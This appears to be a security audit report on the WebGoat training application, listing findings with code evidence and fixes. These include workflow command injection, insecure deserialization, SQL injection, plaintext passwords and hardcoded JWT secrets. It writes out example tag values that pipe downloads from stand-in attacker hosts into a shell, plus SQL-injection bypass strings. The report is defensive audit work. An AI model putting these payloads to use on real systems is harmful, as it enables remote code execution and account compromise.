
## .github/workflows/build.yml

### [LOW] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-1357 / CWE-829 (Reliance on externally-mutable, unverified dependency reference — supply chain)
- **Evidence**:
```
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: The workflow references third-party actions (`pre-commit/action`, `pre-commit-ci/lite-action`) by mutable tag rather than a full-length commit SHA. If the upstream repository (or an account it later transfers to) is compromised or the tag is moved, malicious code would be executed automatically in this repository's CI runners on every push/pull-request build. GitHub's own security hardening guidance requires pinning third-party actions to a full 40-character commit SHA for exactly this reason. Impact: arbitrary code execution in CI, potential token exfiltration within the job's granted permissions, and poisoned build artifacts. First-party actions (`actions/checkout@v7`, `actions/setup-python@v7`) are lower risk but ideally SHA-pinned as well.

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in workflow `run` steps
- **File**: `.github/workflows/release.yml:25-30`
- **CWE**: CWE-78
- **Evidence**:
```
      - name: "Set labels for ${{ github.ref_name }}"
        run: |
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
      - name: Build with Maven
        run: |
          mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow triggers on any pushed tag matching `v*` and interpolates `github.ref_name` directly into `run:` shell scripts using the `${{ }}` expression syntax, which performs no shell escaping. Git ref names allow shell metacharacters (backticks, `$`, `"`, `;`, `|`, `&`, parentheses), so a tag such as ``v`$(curl -s$IFS attacker.sh|sh)` `` or `v";curl$IFSattacker.com|sh;"` is a valid git ref and reaches the shell verbatim. Anyone who can push a tag (any user with write/maintain access, or anyone with permission to create tags/releases if tag creation is not restricted) executes arbitrary code inside the CI runner. The injected code runs in the context of the `release` environment and can exfiltrate `DOCKERHUB_TOKEN`, allowing the attacker to push malicious backdoored images to `webgoat/webgoat:latest` consumed by downstream users, abuse the `contents: write` `GITHUB_TOKEN` to push commits to `main` or tamper releases, and poison the build artifacts attached to the release. Mitigation: pass the value via an environment variable (`env: REF: ${{ github.ref_name }}`) and reference `"$REF"` in the script.

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/release.yml:113,121`
- **CWE**: CWE-1357
- **Evidence**:
```
      - uses: devops-infra/action-commit-push@v1.5.0
        with:
            github_token: "${{ secrets.GITHUB_TOKEN }}"
...
      - uses: devops-infra/action-pull-request@v1.4.0
        with:
            github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: The workflow invokes third-party actions from the `devops-infra` account (individual/community-maintained) pinned only to mutable major-version tags rather than a full commit SHA. If the upstream repository or maintainer account is compromised, a malicious updated action version would automatically run in this workflow with a `GITHUB_TOKEN` granted `contents: write` and `pull-requests: write`, enabling the attacker to push arbitrary commits to `main`, alter release artifacts, or exfiltrate secrets available to the job. This is the release pipeline, so compromise here directly leads to distribution of backdoored WebGoat releases and Docker images. Mitigation: pin all third-party actions to the full 40-character commit SHA of a reviewed version.

## Dockerfile

### [LOW] Base image referenced by mutable tag without digest pinning
- **File**: `Dockerfile:2`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Source / Supply-chain integrity weakness)
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is pulled by a floating tag (`25-jdk-noble`) with no digest pin (`@sha256:...`). The tag contents can silently change between builds, meaning a rebuilt image may inherit a different (potentially compromised or vulnerable) base layer than a previously reviewed one, undermining reproducible builds and supply-chain integrity checks. An attacker who is able to poison or repoint the upstream tag (or a mirror/registry proxy) can inject malicious layers into the build. Pinning by digest or verifying with a digest/Notation/Sigstore policy would mitigate this.

## pom.xml

### [CRITICAL] Vulnerable dependency: XStream 1.4.5 with known remote code execution flaws
- **File**: `pom.xml:112` (version pin, used at lines 146-149 and 333-336)
- **CWE**: CWE-1104 / CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 predates the security overhaul in 1.4.18+. It is affected by numerous critical vulnerabilities, including CVE-2021-21344, CVE-2021-29505 and CVE-2021-39141: when XStream deserializes attacker-controlled XML (WebGoat parses user-supplied XML in its lessons), an attacker can supply a crafted XML payload that instantiates arbitrary classes (e.g. dynamic-proxy/`javax.naming` gadget chains) and achieves remote code execution or loads arbitrary classes. The built-in security framework that blocks these gadgets does not exist in this version, so any deserialization of user input with XStream 1.4.5 is directly exploitable.

### [MEDIUM] Vulnerable dependency: JJWT 0.9.1 (end-of-life, unsafe JSON deserialization on token parsing)
- **File**: `pom.xml:80` (version pin, used at lines 161-164 and 345-348)
- **CWE**: CWE-1104 / CWE-502
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
...
<dependency>
  <groupId>io.jsonwebtoken</groupId>
  <artifactId>jjwt</artifactId>
  <version>${jjwt.version}</version>
</dependency>
```
- **Explanation**: jjwt 0.9.1 (2018) is end-of-life and predates the 0.10/0.11 security rework. Its JSON parser instantiates arbitrary Java types from the `typ`/claims JSON via an outdated bundled Gson, so parsing a token crafted by an attacker can trigger deserialization of unintended classes (denial of service / gadget instantiation), and the library misses later hardening fixes for JWT claim-type handling. WebGoat uses this library in its JWT lessons where tokens are attacker-controlled, making the code path reachable.

### [MEDIUM] Vulnerable dependency pinned: Commons-Collections 3.2.1 (deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104 / CWE-502
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Commons-Collections 3.2.1 is the canonical Java deserialization gadget library (`InvokerTransformer`/`TransformedMap` chains used by ysoserial) and is not upgraded to the remediated 3.2.2 (CVE-2015-7501 family). It is pinned as a shared version property for the project's dependencies ("Shared properties with plugins and version numbers"), so any module that resolves `commons-collections:${commons-collections.version}` ships a library that turns any Java object-deserialization endpoint into remote code execution. Upgrade to 3.2.2 (the fixed version keeps the 3.x API).

### [LOW] Software-composition analysis (OWASP dependency-check) only runs in a non-default profile
- **File**: `pom.xml:832-861`
- **CWE**: CWE-1104 / CWE-1357
- **Evidence**:
```
    <profile>
      <id>owasp</id>
      <activation>
        <activeByDefault>false</activeByDefault>
      </activation>
      ...
      <failBuildOnCVSS>7</failBuildOnCVSS>
```
- **Explanation**: The `dependency-check-maven` scan that fails the build on high-severity CVEs (CVSS ≥ 7) is bound to the opt-in `owasp` profile (`activeByDefault=false`). Normal builds (`mvn verify`) therefore run with no vulnerable-dependency gate, as evidenced by the ancient XStream 1.4.5 and jjwt 0.9.1 remaining in the dependency tree. An attacker who compromises a dependency (or a vulnerable transitive library) is not detected by the default CI pipeline; the check should run on every build.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure deserialization leading to arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes `Runtime.getRuntime().exec(taskAction)` directly inside `readObject()`, meaning any code path that deserializes a `VulnerableTaskHolder` from attacker-controlled data (e.g., a session store, an HTTP parameter Base64-decoded and passed to `ObjectInputStream`, or an exposed deserialization endpoint) results in operating-system command execution. An attacker crafts a serialized object with `taskAction` starting with `sleep ` or `ping ` (e.g., `ping 127.0.0.1 -f -p <payload>` or any allowed command under 22 characters) and sets `requestedExecutionTime` to `LocalDateTime.now()` to satisfy the freshness check at lines 54-60. Both the command prefix check and the timestamp check are attacker-controllable, so neither prevents exploitation. The impact is remote code execution on the server in the context of the application. The weak prefix/length "guard" does not constitute a security control since it only restricts which attacker-chosen command runs. The correct fix is to never execute commands during deserialization (remove the logic from `readObject`) and avoid native Java deserialization of untrusted data entirely.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and verified in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256 (Unprotected Storage of Credentials) / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords supplied at registration and at login are compared as raw plaintext. Any database compromise (SQL injection elsewhere, backup leak, etc.) exposes every user's password immediately, and since users commonly reuse passwords, this enables credential-stuffing attacks against other systems. Spring Security itself marks `NoOpPasswordEncoder` as deprecated and explicitly unsafe; a strong adaptive hash such as `BCryptPasswordEncoder` or `Argon2PasswordEncoder` must be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application. State-changing requests (lesson submissions, user profile/registration actions, admin operations under `/service/admin/**`, POST `/mail`, etc.) can be forged by any external site the logged-in user visits — the session cookie is automatically attached and no CSRF token is required. An attacker can perform any authenticated action on behalf of the victim, including administrative actions if the victim is an admin.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes Spring Security's default protections: no `X-Content-Type-Options: nosniff`, no cache-control headers (allowing caching of authenticated pages on shared proxies), no `X-XSS-Protection`/`Referrer-Policy`, and no HSTS. This weakens defense-in-depth against MIME-sniffing attacks, sensitive page caching, and cacheable responses after logout (since `Cache-Control` is no longer forced on authenticated responses).

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
"/actuator/**")
    .permitAll()
```
- **Explanation**: The wildcard matcher makes the entire actuator surface unauthenticated. If sensitive actuator endpoints such as `/actuator/env`, `/actuator/heapdump`, `/actuator/beans`, `/actuator/configprops`, or `/actuator/mappings` are enabled (Spring Boot defaults expose `health` and `info`, but many deployments enable more), an anonymous attacker can harvest environment variables, configuration properties, and secrets (e.g., database credentials, API keys) from `/actuator/env` or `/actuator/heapdump`. The whole `/actuator/**` path should be restricted to authenticated administrators instead of `permitAll()`.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization on DELETE /mail allows any user to wipe all mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The endpoint performs no authentication or ownership check: it does not read the `Authentication` principal, does not scope the deletion to the current user, and calls `deleteAll()` on the whole repository. Any user (or unauthenticated attacker, since other endpoints in this controller explicitly tolerate a null `Authentication`, suggesting `/mail/**` is not fully locked down) can issue a single `DELETE /mail` request and permanently erase every user's mailbox contents — a trivial denial-of-service against the mail feature and destruction of lesson state for all users. The deletion should be restricted to the authenticated user's own messages (e.g., `deleteByRecipient(username)`), with an authorization check enforcing it.

### [MEDIUM] Unauthenticated mail sending allows arbitrary email spoofing/injection into user mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The `sendEmail` endpoint accepts a fully attacker-controlled `Email` object (recipient, sender, title, body) with no authentication requirement and no validation that the sender matches the authenticated principal — in contrast to `mail()` and `count()`, which at least derive the username from `Authentication`. An unauthenticated attacker can POST an `Email` addressed to any recipient, impersonating any sender (e.g., an "admin" or "password reset" sender). This enables phishing/social-engineering attacks against other users through the trusted in-app mailbox UI, and pollutes other users' lesson state. The endpoint should require authentication and derive/validate the sender identity server-side. (Note: the `time` stamping only fixes the timestamp field; the sender/recipient remain client-controlled.)

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username concatenation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. Since `addUser()` accepts arbitrary attacker-supplied usernames, an attacker can register a username containing a double quote and SQL syntax (e.g., `foo" authorization dba; <arbitrary SQL>; --`) to execute arbitrary SQL against the database with the privileges of the application's DB user. This allows data exfiltration, modification, or destruction of the WebGoat database.

### [HIGH] Passwords stored in plain text
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256
- **Evidence**:
```java
  * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
  *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
 ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The code explicitly documents and performs storage of passwords in plain text (using `NoOpPasswordEncoder` per the javadoc). Any database read (SQL injection, backup leak, log/debug exposure) directly reveals user credentials, which is especially dangerous given the SQL injection above. Passwords must be hashed with a strong adaptive hash (e.g., BCrypt/Argon2).

### [MEDIUM] Account takeover via `addUser` on existing username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:44-47`
- **CWE**: CWE-284
- **Evidence**:
```java
    var userAlreadyExists = userRepository.existsByUsername(username);
    var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: `addUser` performs no authentication and unconditionally saves a `WebGoatUser` constructed from the caller-supplied username and password, even when the username already exists (the `userAlreadyExists` flag only suppresses tracker/lesson/email creation). An unauthenticated attacker can call the registration flow with a victim's username and a password they control, overwriting or shadowing the victim's stored credentials and taking over the account.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via omitted security-question parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-287 (Improper Authentication) / CWE-645 (Overly Restrictive Account Verification)
- **Evidence**:
```java
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The verification logic only rejects the request when a known security-question key is present *and* its answer is wrong. The correctness checks are entirely skipped when the expected keys (`secQuestion0`/`secQuestion1`) are absent from the submitted map. Additionally, the only size constraint is `submittedQuestions.size() == 2`, which does not require the keys to match. An attacker who knows (or guesses/brute-forces) a victim's `userId` can submit any two answers under arbitrary parameter names, e.g. `userId=1223445&secQuestion2=foo&secQuestion3=bar`. Both `containsKey` checks evaluate to false, all validation short-circuits, and `verifyAccount` returns `true`, letting the attacker bypass the account-verification step (recovery flow) without knowing any security answer. A secondary flaw is that the `userId` argument is never validated — answers are always compared against the hardcoded `verifyUserId`'s questions regardless of which account is being verified, so the same trivially-bypassed check applies to any user.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query via concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44-49`
- **CWE**: CWE-89
- **Evidence**:
```java
    PreparedStatement statement =
        connection.prepareStatement(
            "select password from challenge_users where userid = '"
                + username_login
                + "' and password = '"
                + password_login
                + "'");
    ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` object is used, the SQL query is built by string concatenation of the attacker-controlled `password_login` (and `username_login`) request parameters instead of binding them via `?` placeholders. Since the check at line 39 forces `username_login` to be the literal string `Larry`, an attacker simply posts `username_login=Larry` and `password_login=' OR '1'='1` (or `' OR 1=1 --`). The resulting query becomes `... where userid = 'Larry' and password = '' OR '1'='1'`, which always matches a row, so `resultSet.next()` succeeds, the authentication check is bypassed, and the flag for challenge 5 is disclosed to the attacker (`flags.getFlag(5)` is returned in the response). Depending on the underlying database, an attacker could also escalate to UNION-based extraction of arbitrary data or stacked queries. The impact is complete authentication bypass for this endpoint and exposure of the secret flag. The fix is to parameterize the query: `where userid = ? and password = ?` and bind values with `statement.setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### LOW Weak RSA public exponent randomly selected from small Fermat primes
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-42`
- **CWE**: CWE-326
- **Evidence**:
```java
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key generation routine randomly picks the RSA public exponent from a list that includes the cryptographically weak values 3, 5, 17, and 257, instead of consistently using a safe exponent such as 65537. Keys generated with e = 3 or e = 5 have a much reduced security margin: if any part of the signing/verification path (here PKCS#1 v1.5 via `SHA256withRSA`) were implemented laxly (e.g., missing padding checks, truncated hash DER, or if the signature scheme were ever swapped for a raw/unpadded variant), signatures become forgeable via the Bleichenbacher e=3 signature-forgery technique, since a forged signature value only needs its cube (or 5th power) to have the correct low-order structure. This parameter choice is contrary to current recommendations (NIST SP 800-56B / FIPS 186-5, which mandate e = 65537 for generated keys) and constitutes an insecure cryptographic configuration. Note the impact is limited here because the code uses standard JCA `SHA256withRSA`, which performs correct PKCS#1 v1.5 padding — hence the LOW severity rather than HIGH.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of unsalted MD5 for hashing secrets/password-like values
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint computes an unsalted MD5 digest of a secret value and returns it to the client. MD5 is a broken hash function for password/secret storage: it is fast to brute-force and unsalted hashes can be trivially reversed via precomputed rainbow tables. An attacker who obtains any MD5 digest produced by this code (it is returned directly in the HTTP response body of `/crypto/hashing/md5`) can recover the underlying plaintext in seconds using public hash-lookup databases or by brute-forcing the small candidate space. The same pattern exists at line 56 for the SHA-256 variant, which while not broken, is still an unsalted fast hash unsuitable for protecting secrets. Impact: disclosure of the "secret" values the application intends to protect. A memory-hard, salted KDF (e.g., Argon2, bcrypt, PBKDF2) should be used for any password/secret material.

### [LOW] Insecure random number generator used to select secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37` (also line 55)
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable from a small amount of observed output or the seed time. Here it is used to select a secret that is then stored in the session and used as the answer to a challenge, so an attacker able to predict the PRNG state (or simply observing the returned hash, given the 5-element candidate space) can determine the secret without solving the challenge. Impact is limited in this specific context because the secret space is only 5 hardcoded dictionary values, which is why the severity is LOW rather than higher. `java.security.SecureRandom` should be used whenever randomness influences a security decision.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization of User-Controlled Input Leading to Remote Code Execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The endpoint `/InsecureDeserialization/task` accepts an attacker-supplied Base64 string, decodes it, and passes it directly to `ObjectInputStream.readObject()` with no look-ahead deserialization filter (no `ObjectInputFilter`), no allowlist, and no signature/HMAC verification. The `instanceof VulnerableTaskHolder` check on line 46 occurs **after** `readObject()` on line 45 has already completed, so it provides no protection: the entire gadget chain executes as a side effect of `readObject()` itself, before any type validation happens. The classpath includes `org.dummy.insecure.framework.VulnerableTaskHolder`, a known gadget whose `readObject()` executes an OS command (e.g., `sleep`/`ping`) read from the serialized stream. An authenticated attacker can craft a serialized payload containing a `VulnerableTaskHolder` (or any other gadget chain available on the application classpath, e.g., Commons-Collections-style chains if present) to execute arbitrary operating-system commands in the context of the WebGoat server process, achieving full remote code execution. The timing-based checks (`delay` between 3000–7000 ms) only gate the lesson's success result and do not mitigate the code execution, which happens during deserialization regardless of the checks' outcome.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session ID generation allows session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-344 (Use of Invariant Value for Security Decision)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
public static final Supplier<Authentication> AUTHENTICATION_SUPPLIER =
    () -> Authentication.builder().id(GENERATE_SESSION_ID.get()).build();
```
- **Explanation**: Session IDs are generated with a simple `++id` counter (seeded with a guessable `java.util.Random` value rather than `SecureRandom`) concatenated with the current epoch millisecond. The IDs are strictly monotonically increasing, so an attacker who observes or obtains one valid session ID can trivially predict other users' session IDs by incrementing/decrementing the numeric prefix and brute-forcing the millisecond timestamp component. Because `authenticate()` treats any ID present in the shared session queue as authenticated (line 40-44), guessing a valid ID grants full account/session takeover (broken authentication / session hijacking). Additionally, sessions are stored in a shared, application-scoped, non-thread-safe `LinkedList` with FIFO eviction at only 50 entries, which makes concurrent modification and rapid session eviction possible. Session IDs must be generated with a cryptographically secure random source (e.g., `SecureRandom`, 128+ bits of entropy) and bound per-user.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference – missing authorization on profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:52-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-862 (Missing Authorization)
- **Evidence**:
```java
String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
// this is where it starts ... accepting the user submitted ID and assuming it will be the same
// as the logged in userId and not checking for proper authorization
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  // let's get this started ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  // we will persist in the session object for now in case we want to refer back or use it later
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The `PUT /IDOR/profile/{userId}` endpoint accepts an attacker-controlled `userId` path variable and a JSON body containing `userId`, `color`, and `role`. Although the authenticated user's ID is retrieved (`authUserId`), the code never rejects the request when the submitted user ID differs from the authenticated one — instead, that exact condition triggers the profile update branch (lines 52–58). Any authenticated user can enumerate or guess another user's ID and modify that victim's profile attributes, including the victim's `role` value, with no authorization check. The tampered profile is persisted in the session (`userSessionData.setValue(...)`), so the change is effective for subsequent use. Impact: horizontal privilege escalation / broken access control allowing unauthorized modification of other users' profile data and role.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference – horizontal access control missing on profile view
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
- **Explanation**: The endpoint accepts an attacker-controlled `userId` path variable and constructs a `UserProfile` directly from it without verifying that the requested profile belongs to the authenticated session user. The only check comparing `userId` to `authUserId` (line 49) is used as a gate for the *vulnerable* flow — if the IDs differ, the request proceeds and the other user's profile data (name, personal details, etc. from `profileToMap()`) is returned in the response `output`. Any user with a session where `idor-authenticated-as` is set can enumerate other users' IDs (e.g. `GET /IDOR/profile/2342388`) and retrieve their profile data. Impact: unauthorized disclosure of other users' personal information via a broken object-level authorization (IDOR/BOLA) vulnerability. Remediation: perform a server-side ownership/authorization check against the authenticated principal before returning any profile data, and avoid reflecting user-controlled identifiers into authorization decisions. (Note: this is an intentionally vulnerable WebGoat lesson endpoint — the code comment on lines 52–53 acknowledges the missing check — so it must not be deployed in a production environment.)

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The password used for user authentication and, more importantly, the HMAC secret used to sign every JWT are hardcoded in the source. Anyone with access to the code (or the compiled artifact) can extract `JWT_PASSWORD` and forge arbitrarily signed JWTs — e.g., a token with `"user": "Tom"` (bypassing the `"Jerry"` check on line 94) or elevated `admin` claims (line 68) — and have them accepted by `checkout` (line 91) and `newToken` (line 121). This completely defeats token-based authentication for the application. The hardcoded `PASSWORD` also makes Jerry's account trivially compromised via the `/JWT/refresh/login` endpoint.

### [MEDIUM] Access tokens issued without expiration (non-expiring JWTs)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```
    String token =
        Jwts.builder()
            .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
            .setClaims(claims)
            .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
            .compact();
```
- **Explanation**: The JWT builder never calls `setExpiration()`, so the minted access tokens carry no `exp` claim and never expire — even though a refresh-token flow exists precisely to issue short-lived access tokens. A leaked access token remains valid forever, making token theft persistent. Additionally, `setIssuedAt` is set 10 days in the future, corrupting any downstream `iat`-based validation or auditing.

### [MEDIUM] Expired JWTs accepted in the refresh-token flow
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }
```
- **Explanation**: The `/JWT/refresh/newToken` endpoint deliberately swallows `ExpiredJwtException` and proceeds to mint fresh access tokens using the `user` claim from the expired token, as long as the presented refresh token is valid. An attacker who steals an expired bearer token belonging to a victim (e.g., from logs) plus a valid refresh token can obtain new, valid access tokens impersonating that victim. The expired-token check is effectively bypassed, and the refresh token is never bound to the user it was issued for.

### [MEDIUM] Refresh tokens are not bound to the user identity
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131-133`
- **CWE**: CWE-287
- **Evidence**:
```
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
